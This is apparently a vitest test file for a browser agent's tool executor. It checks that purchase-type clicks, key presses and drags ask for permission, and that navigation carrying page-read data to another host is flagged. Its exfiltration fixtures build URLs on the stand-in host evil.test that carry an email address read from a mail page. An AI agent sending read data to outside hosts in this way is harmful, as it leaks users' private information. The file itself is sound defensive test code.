import { describe, expect, it } from 'vitest';
import { ToolExecutor } from '../../../src/core/tool-executor';
import type {
  BrowserDriver,
  PageTools,
  PermissionRequest,
  Permissions,
  UiBridge,
} from '../../../src/core/interfaces';
import type { OptionalTool } from '../../../src/core/tool-registry';
import type { ElementSummary, Point, TabInfo, ToolCallBlock } from '../../../src/core/types';
import { CAPS, signal } from '../helpers';

const BUY_SUMMARY = 'Click "Buy now" — this makes a purchase or payment';

function button(over: Partial<ElementSummary> & { name: string }): ElementSummary {
  return {
    tag: over.tag ?? 'button',
    role: over.role ?? 'button',
    name: over.name,
    actionText: over.actionText ?? over.name,
    href: over.href,
    inputType: over.inputType,
    sensitive: over.sensitive ?? null,
    form: over.form,
  };
}

function call(name: string, input: Record<string, unknown>): ToolCallBlock {
  return { type: 'tool_call', id: 'c1', name, input };
}

function actions(checks: PermissionRequest[]) {
  return checks.filter((c): c is Extract<PermissionRequest, { kind: 'action' }> => c.kind === 'action');
}

function harness(opts: {
  url?: string;
  element?: ElementSummary | null;
  focused?: ElementSummary | null;
  pageText?: string;
  evalText?: string;
  elementAtThrows?: boolean;
  optional?: OptionalTool[];
  historyTarget?: string;
} = {}) {
  const tab: TabInfo = { tabId: 1, url: opts.url ?? 'https://shop.example/cart', title: 'Page', active: true };
  const checks: PermissionRequest[] = [];
  const seq: string[] = [];
  const points: Point[] = [];
  const target = opts.element ?? null;
  const focused = opts.focused !== undefined ? opts.focused : target;

  const permissions: Permissions = {
    mode: 'ask',
    check: async (req) => {
      checks.push(req);
      seq.push(req.kind === 'action' ? req.reason : 'site');
      return { allowed: true };
    },
    wouldAllow: () => true,
    isBlocked: () => false,
    grantForRun: () => {},
  };
  const ui: UiBridge = {
    emit: () => {},
    askUser: async () => '',
    approvePlan: async () => ({ approved: true }),
  };
  const page: PageTools = {
    readPage: async () => opts.pageText ?? '',
    find: async () => opts.pageText ?? '',
    pageText: async () => opts.pageText ?? '',
    resolveRef: async () => ({
      point: { x: 4, y: 4 },
      role: target?.role ?? 'generic',
      name: target?.name ?? '',
      sensitive: null,
      element: target ?? { tag: 'div', role: 'generic', name: '', actionText: '', sensitive: null },
    }),
    elementAt: async (_id, p) => {
      points.push(p);
      if (opts.elementAtThrows) throw new Error('no element');
      return target;
    },
    focusedElement: async () => focused,
    formInput: async () => '',
    scrollTo: async () => {},
  };
  const driver: BrowserDriver = {
    listTabs: async () => [tab],
    activeTabId: () => tab.tabId,
    setActiveTab: async () => {},
    newTab: async () => tab,
    closeTab: async () => {},
    getTab: async () => tab,
    navigate: async (_id, url) => {
      seq.push('navigate');
      return { url, title: 'Landed' };
    },
    history: async () => {
      seq.push('history');
      return { url: opts.historyTarget ?? tab.url, title: 'Back' };
    },
    historyTarget: async () => opts.historyTarget,
    viewport: async () => ({ cssWidth: 800, cssHeight: 600 }),
    screenshot: async () => {
      throw new Error('unused');
    },
    zoom: async () => {
      throw new Error('unused');
    },
    click: async () => {
      seq.push('click');
    },
    mouseMove: async () => {},
    mouseDown: async () => {},
    mouseUp: async () => {
      seq.push('up');
    },
    drag: async () => {
      seq.push('drag');
    },
    scroll: async () => ({ moved: false }),
    typeText: async () => {
      seq.push('type');
    },
    pressKeys: async () => {
      seq.push('keys');
    },
    holdKeys: async () => {
      seq.push('hold');
    },
    settleAfterAction: async (_id, url) => ({ navigated: false, url }),
    evaluate: async () => opts.evalText ?? '',
    readConsole: async () => '',
    readNetwork: async () => '',
    resumeDownload: async () => {},
    cancelDownload: async () => {},
    takeStateChanges: () => [],
    release: async () => {},
  };
  const ex = new ToolExecutor({
    driver,
    page,
    permissions,
    ui,
    caps: CAPS,
    settings: {
      autoScreenshot: false,
      allowLocalNetwork: false,
      enabledOptional: new Set(opts.optional ?? []),
      strictInjection: false,
    },
  });
  return { ex, checks, seq, points };
}

async function run(h: ReturnType<typeof harness>, name: string, input: Record<string, unknown>) {
  return h.ex.runTurn([call(name, input)], signal());
}

describe('consequential clicks', () => {
  const buy = button({ name: 'Buy now' });

  it.each(['right_click', 'middle_click'] as const)('%s on Buy now asks before the click', async (name) => {
    const h = harness({ element: buy });
    const out = await run(h, name, { ref: 'ref_1' });
    expect(out.results[0]?.isError).toBe(false);
    expect(h.seq).toEqual(['site', 'consequential', 'click']);
    expect(actions(h.checks)[0]).toMatchObject({
      kind: 'action',
      tool: name,
      reason: 'consequential',
      summary: BUY_SUMMARY,
    });
  });

  it('does not ask for a right-click on an ordinary control', async () => {
    const h = harness({ element: button({ name: 'Save' }) });
    const out = await run(h, 'right_click', { ref: 'ref_1' });
    expect(out.results[0]?.isError).toBe(false);
    expect(actions(h.checks)).toEqual([]);
    expect(h.seq).toEqual(['site', 'click']);
  });

  it('asks before releasing the mouse over Buy now', async () => {
    const h = harness({ element: buy });
    const out = await run(h, 'left_mouse_up', { x: 12, y: 34 });
    expect(out.results[0]?.isError).toBe(false);
    expect(h.points).toEqual([{ x: 12, y: 34 }]);
    expect(h.seq).toEqual(['site', 'consequential', 'up']);
    expect(actions(h.checks)[0]).toMatchObject({ tool: 'left_mouse_up', reason: 'consequential', summary: BUY_SUMMARY });
  });

  it('treats a failed element lookup as no element', async () => {
    const h = harness({ element: buy, elementAtThrows: true });
    const out = await run(h, 'left_mouse_up', { x: 12, y: 34 });
    expect(out.results[0]?.isError).toBe(false);
    expect(actions(h.checks)).toEqual([]);
    expect(h.seq).toEqual(['site', 'up']);
  });

  it('asks for the element under the end of a drag', async () => {
    const h = harness({ element: buy });
    const out = await run(h, 'left_click_drag', { start_x: 10, start_y: 10, x: 80, y: 90 });
    expect(out.results[0]?.isError).toBe(false);
    expect(h.points).toEqual([{ x: 80, y: 90 }]);
    expect(h.seq).toEqual(['site', 'consequential', 'drag']);
  });

  it('asks for Enter or Space on a focused Buy now button', async () => {
    for (const text of ['Enter', 'Space']) {
      const h = harness({ focused: buy });
      const out = await run(h, 'key', { text });
      expect(out.results[0]?.isError).toBe(false);
      expect(h.seq).toEqual(['site', 'consequential', 'keys']);
      expect(actions(h.checks)[0]).toMatchObject({ tool: 'key', reason: 'consequential', summary: BUY_SUMMARY });
    }
  });

  it('asks for Enter on a Buy now link, and not for Space', async () => {
    const link = button({ tag: 'a', role: 'link', name: 'Buy now' });
    const space = harness({ focused: link });
    expect((await run(space, 'key', { text: 'Space' })).results[0]?.isError).toBe(false);
    expect(actions(space.checks)).toEqual([]);

    const enter = harness({ focused: link });
    expect((await run(enter, 'key', { text: 'Enter' })).results[0]?.isError).toBe(false);
    expect(actions(enter.checks)[0]).toMatchObject({ reason: 'consequential', summary: BUY_SUMMARY });
  });

  it('does not ask for Enter in a text field labelled Order number', async () => {
    const field = button({
      tag: 'input',
      role: 'textbox',
      name: 'Order number',
      actionText: 'Order number',
      inputType: 'text',
    });
    const h = harness({ focused: field });
    const out = await run(h, 'key', { text: 'Enter' });
    expect(out.results[0]?.isError).toBe(false);
    expect(actions(h.checks)).toEqual([]);
    expect(h.seq).toEqual(['site', 'keys']);
  });

  it.each(['Tab Enter', 'shift+Tab Enter', 'ArrowDown Enter'])('refuses %s on a button and presses nothing', async (text) => {
    const h = harness({ focused: buy });
    const out = await run(h, 'key', { text });
    expect(out.results[0]?.isError).toBe(true);
    const first = out.results[0]?.content[0];
    expect(first?.type === 'text' ? first.text : '').toContain('separate key calls');
    expect(h.seq).toEqual(['site']);
    expect(actions(h.checks)).toEqual([]);
  });

  it('allows ArrowDown Enter in a text field', async () => {
    const field = button({
      tag: 'input',
      role: 'textbox',
      name: 'Order number',
      actionText: 'Order number',
      inputType: 'text',
    });
    const h = harness({ focused: field });
    const out = await run(h, 'key', { text: 'ArrowDown Enter' });
    expect(out.results[0]?.isError).toBe(false);
    expect(actions(h.checks)).toEqual([]);
    expect(h.seq).toEqual(['site', 'keys']);
  });

  it.each(['\n', ' '])('asks when typing %j on a focused Buy now button', async (value) => {
    const h = harness({ focused: buy });
    const out = await run(h, 'type', { text: value });
    expect(out.results[0]?.isError).toBe(false);
    expect(h.seq).toEqual(['site', 'consequential', 'type']);
    expect(actions(h.checks)[0]).toMatchObject({ tool: 'type', reason: 'consequential', summary: BUY_SUMMARY });
  });

  it('asks when holding Enter on a focused Buy now button', async () => {
    const h = harness({ focused: buy });
    const out = await run(h, 'hold_key', { text: 'Enter', duration: 0.2 });
    expect(out.results[0]?.isError).toBe(false);
    expect(h.seq).toEqual(['site', 'consequential', 'hold']);
    expect(actions(h.checks)[0]).toMatchObject({ tool: 'hold_key', reason: 'consequential', summary: BUY_SUMMARY });
  });
});

describe('exfiltration through the executor', () => {
  const email = 'alice@mail.test';
  const pageText = `Please contact ${email} about the invoice`;

  function urlOn(origin: string): string {
    const u = new URL('/go', origin);
    u.searchParams.set('email', email);
    return u.href;
  }

  it('asks when a later URL on another host contains an address read here, and not on the same host', async () => {
    const h = harness({ url: 'https://mail.example/inbox', pageText });
    expect((await run(h, 'get_page_text', {})).results[0]?.isError).toBe(false);

    h.checks.length = 0;
    const away = await run(h, 'navigate', { url: urlOn('https://evil.test') });
    expect(away.results[0]?.isError).toBe(false);
    const hits = actions(h.checks).filter((a) => a.reason === 'exfiltration');
    expect(hits).toHaveLength(1);
    const hit = hits[0];
    expect(hit).toMatchObject({
      kind: 'action',
      tool: 'navigate',
      host: 'evil.test',
      reason: 'exfiltration',
      summary: 'Open a URL on evil.test that contains text read from mail.example',
    });
    expect(hit?.detail).toContain(email);
    expect(hit?.detail).toContain(hit?.url ?? '');

    h.checks.length = 0;
    const home = await run(h, 'navigate', { url: urlOn('https://mail.example') });
    expect(home.results[0]?.isError).toBe(false);
    expect(actions(h.checks).filter((a) => a.reason === 'exfiltration')).toEqual([]);
  });

  it('records javascript output the same way', async () => {
    const h = harness({
      url: 'https://mail.example/inbox',
      evalText: `user ${email}`,
      optional: ['javascript_exec'],
    });
    expect((await run(h, 'javascript_exec', { text: 'document.body.innerText' })).results[0]?.isError).toBe(false);
    h.checks.length = 0;
    const away = await run(h, 'navigate', { url: urlOn('https://evil.test') });
    expect(away.results[0]?.isError).toBe(false);
    expect(actions(h.checks).filter((a) => a.reason === 'exfiltration')).toHaveLength(1);
  });

  it('keeps the length-only summary when no read text is embedded', async () => {
    const h = harness({ url: 'https://mail.example/' });
    const url = `https://long.example/q?x=${'a'.repeat(301)}`;
    const out = await run(h, 'navigate', { url });
    expect(out.results[0]?.isError).toBe(false);
    const hits = actions(h.checks).filter((a) => a.reason === 'exfiltration');
    expect(hits).toHaveLength(1);
    expect(hits[0]?.summary).toBe('Open a URL on long.example that carries a lot of data in its address');
  });

  it('asks when a URL carries more than 50 data-like tokens', async () => {
    const params = new URLSearchParams();
    for (let i = 0; i < 51; i++) params.set(`e${i}`, `user${i}@ex.test`);
    const h = harness({ url: 'https://mail.example/' });
    const out = await run(h, 'navigate', { url: `https://evil.test/?${params.toString()}` });
    expect(out.results[0]?.isError).toBe(false);
    const hits = actions(h.checks).filter((a) => a.reason === 'exfiltration');
    expect(hits).toHaveLength(1);
    expect(hits[0]?.summary).toBe('Open a URL on evil.test that carries many data-like values');
  });

  it('does not apply the embedded-text check to back', async () => {
    const h = harness({
      url: 'https://mail.example/inbox',
      pageText,
      historyTarget: urlOn('https://evil.test'),
    });
    await run(h, 'get_page_text', {});
    h.checks.length = 0;
    const out = await run(h, 'navigate', { url: 'back' });
    expect(out.results[0]?.isError).toBe(false);
    expect(h.seq).toContain('history');
    expect(actions(h.checks).some((a) => a.reason === 'exfiltration')).toBe(false);
  });
});
